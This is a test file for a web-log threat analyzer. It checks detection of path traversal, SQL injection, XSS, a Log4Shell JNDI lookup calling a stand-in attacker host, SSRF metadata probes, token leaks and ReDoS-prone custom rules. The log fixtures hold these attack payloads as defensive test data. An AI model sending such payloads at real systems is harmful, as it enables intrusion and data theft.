import { describe, expect, it } from 'vitest';
import { analyzeLogs } from '../src/engine/analyzer.ts';
import { compileCustomRules } from '../src/engine/rules.ts';

describe('evaluateEventRules & custom rules', () => {
  it('detects double-encoded path traversal, SQLi, XSS, and JNDI RCE while ignoring healthy requests', () => {
    const logs = [
      '203.0.113.10 - - [30/Dec/2026:10:00:01 +0000] "GET /api/v1/users?sort=asc&limit=20 HTTP/1.1" 200 500 "-" "Mozilla/5.0"',
      '185.220.101.44 - - [30/Dec/2026:10:00:02 +0000] "GET /static/%252e%252e%252f%252e%252e%252fetc/passwd HTTP/1.1" 400 120 "-" "curl/8.5"',
      '198.51.100.77 - - [30/Dec/2026:10:00:03 +0000] "GET /items?id=1%27%20UNION%20SELECT%201,2-- HTTP/1.1" 500 300 "-" "sqlmap/1.8"',
      '91.240.118.29 - - [30/Dec/2026:10:00:04 +0000] "GET /login?user=$%7Bjndi:ldap://evil.test/x%7D HTTP/1.1" 400 100 "-" "nuclei/3.1"',
      '192.0.2.99 - - [30/Dec/2026:10:00:05 +0000] "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 800 "-" "Mozilla/5.0"',
    ].join('\n');

    const report = analyzeLogs(logs);
    const categories = new Set(report.findings.map((f) => f.category));

    expect(categories.has('path_traversal')).toBe(true);
    expect(categories.has('sqli')).toBe(true);
    expect(categories.has('command_injection')).toBe(true);
    expect(categories.has('xss_probe')).toBe(true);
    expect(categories.has('scanner_probe')).toBe(true);

    // Healthy IP should have zero findings
    expect(report.findings.some((f) => f.sourceIp === '203.0.113.10')).toBe(false);
  });

  it('detects SSRF cloud metadata probes and boosts impact when HTTP status is 200 or 500', () => {
    const logs = [
      '198.51.100.23 - - [30/Dec/2026:16:00:01 +0000] "GET /api/preview?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1" 200 1420 "-" "curl/8.6"',
      '198.51.100.24 - - [30/Dec/2026:16:00:02 +0000] "GET /api/preview?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1" 403 140 "-" "curl/8.6"',
    ].join('\n');

    const report = analyzeLogs(logs);
    const hit200 = report.findings.find((f) => f.sourceIp === '198.51.100.23');
    const blocked403 = report.findings.find((f) => f.sourceIp === '198.51.100.24');

    expect(hit200?.category).toBe('ssrf_probe');
    expect(hit200?.impactTag).toBe('potential_hit');
    expect(blocked403?.impactTag).toBe('blocked');
    expect(hit200!.score).toBeGreaterThan(blocked403!.score);
  });

  it('supports custom user-defined rules and blocks ReDoS nested quantifiers safely', () => {
    const check = compileCustomRules([
      {
        id: 'USR-1',
        name: 'Safe Internal Endpoint Probe',
        severity: 'high',
        score: 35,
        pattern: '/debug/pprof',
        caseInsensitive: true,
        target: 'path',
        enabled: true,
        description: 'Detects access attempts to Go pprof endpoints.',
      },
      {
        id: 'USR-BAD',
        name: 'ReDoS Pattern',
        severity: 'high',
        score: 35,
        pattern: '(a+)+$',
        caseInsensitive: false,
        target: 'path',
        enabled: true,
        description: 'Unsafe nested quantifier.',
      },
    ]);

    expect(check.compiled).toHaveLength(1);
    expect(check.warnings).toHaveLength(1);
    expect(check.warnings[0]).toContain('ReDoS');

    const log =
      '198.51.100.50 - - [30/Dec/2026:11:00:00 +0000] "GET /debug/pprof/heap HTTP/1.1" 403 100 "-" "curl/8.0"';
    const report = analyzeLogs(log, { customRules: check.compiled.map((c) => c.rule) });
    expect(report.summary.totalThreats).toBe(1);
    expect(report.findings[0].category).toBe('custom_rule');
    expect(report.findings[0].ruleName).toBe('Safe Internal Endpoint Probe');
  });

  it('detects secret/credential leaks and dangerous HTTP methods while respecting path/rule suppression', () => {
    const logs = [
      '198.51.100.60 - - [30/Dec/2026:12:00:01 +0000] "GET /login?token=eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.sig123456 HTTP/1.1" 200 120 "-" "curl/8.5"',
      '198.51.100.61 - - [30/Dec/2026:12:00:02 +0000] "TRACE /healthcheck HTTP/1.1" 200 90 "-" "curl/8.5"',
    ].join('\n');

    const full = analyzeLogs(logs);
    expect(full.findings.some((f) => f.ruleId === 'SEC-001')).toBe(true);
    expect(full.findings.some((f) => f.ruleId === 'METH-001')).toBe(true);

    const suppressed = analyzeLogs(logs, {
      suppressedPaths: ['/healthcheck'],
      suppressedRuleIds: ['SEC-001'],
    });
    expect(suppressed.summary.totalThreats).toBe(0);
    expect(suppressed.findings.some((f) => !f.allowlisted && f.ruleId === 'METH-001')).toBe(false);
    expect(suppressed.findings.some((f) => f.ruleId === 'SEC-001')).toBe(false);
  });
});
